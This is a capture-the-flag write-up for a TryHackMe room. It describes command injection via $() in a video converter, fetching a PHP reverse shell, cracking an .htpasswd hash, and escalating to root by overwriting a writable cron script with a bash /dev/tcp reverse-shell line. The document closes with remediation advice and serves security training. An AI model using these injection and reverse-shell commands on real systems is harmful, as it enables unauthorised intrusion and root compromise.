# ConvertMyVideo — TryHackMe (Medium)

**Techniques:** Command injection in a video-conversion feature,
`.htpasswd` hash cracking, writable root-run cleanup script

## Overview

A video converter app shells out to an external tool without sanitizing
input, giving straightforward command injection. From a `www-data` shell,
a leaked `.htpasswd` file cracks into valid admin credentials (and
confirms a hint answer), and a world-writable cleanup script that runs on
a schedule as root gives the final privilege escalation.

## Recon

```bash
nmap -sC -sV -Pn 10.112.141.81
```

```
22/tcp open  ssh   OpenSSH 7.6p1
80/tcp open  http  Apache 2.4.29
```

```bash
gobuster dir -u http://10.112.141.81/ -w /usr/share/wordlists/dirb/common.txt
```

```
admin   (Status: 401)
images  (301)
js      (301)
tmp     (301)
```

`/admin` needs HTTP basic auth, which isn't solved yet at this point.

## Finding the Command Injection

The main app converts videos, and testing special characters in its input
shows the backend runs a shell command built from user input:

![App executing code unsafely](images/unsafe-code-execution.png)

Several bypass characters get filtered, but `$()` command substitution
goes through unfiltered:

![Confirming command execution via $()](images/dollar-paren-injection.png)

## Getting a Shell

Writing a standard PHP reverse shell (pentestmonkey) to `shell.php` and
hosting it:

```bash
python3 -m http.server 7999
```

Using the command injection to fetch it onto the target (e.g. via
`curl`/`wget` inside the injected command), then triggering it:

```bash
nc -lvnp 4444
curl http://10.112.141.81/shell.php
```

![Reverse shell connecting back](images/reverse-shell-connect.png)

```bash
python3 -c "import pty;pty.spawn('/bin/bash')"
```

## Flag and Credential Leak

```bash
cat flag.txt
```

```
flag{[REDACTED]}
```

```bash
cat .htpasswd
```

```
itsmeadmin:$apr1$...
```

Username `itsmeadmin` answers one of the room's questions directly.
Cracking the hash:

```bash
hashcat -m 1600 -a 0 --username hash.txt ~/Downloads/rockyou.txt
```

```
password: [REDACTED]
```

## Privilege Escalation: Writable Cleanup Script

```bash
cat /var/www/html/tmp/clean.sh
```

```
rm -rf downloads
```

A script in a web-writable directory, almost certainly run on a schedule
as root (cron). Overwriting it with a reverse shell payload:

```bash
echo "bash -i >& /dev/tcp/<attacker-ip>/5555 0>&1" > clean.sh
nc -lvnp 5555
```

Once the scheduled task fires:

```bash
cat /root/root.txt
```

```
flag{[REDACTED]}
```

**Why this works:** a script that's writable by the web server user but
executed with higher privileges (via cron, as here) is a direct privilege
escalation path, whoever can write to it controls what runs as that
higher-privileged account.

## Fix It

- Never pass user input to a shell command (`exec`, `shell_exec`,
  backticks, etc.) without strict validation. Blocklisting characters is
  fragile, `$()` substitution bypassed the filter here. Use an allowlist
  or avoid shelling out entirely.
- Don't expose `.htpasswd` (or any dotfile) over HTTP. Configure the web
  server to deny access to dotfiles globally.
- Use strong, unique passwords, this one was crackable with a common
  wordlist.
- Any script executed with elevated privileges (via cron, a sudo rule,
  etc.) must not be writable by a lower-privileged account, including the
  web server user.
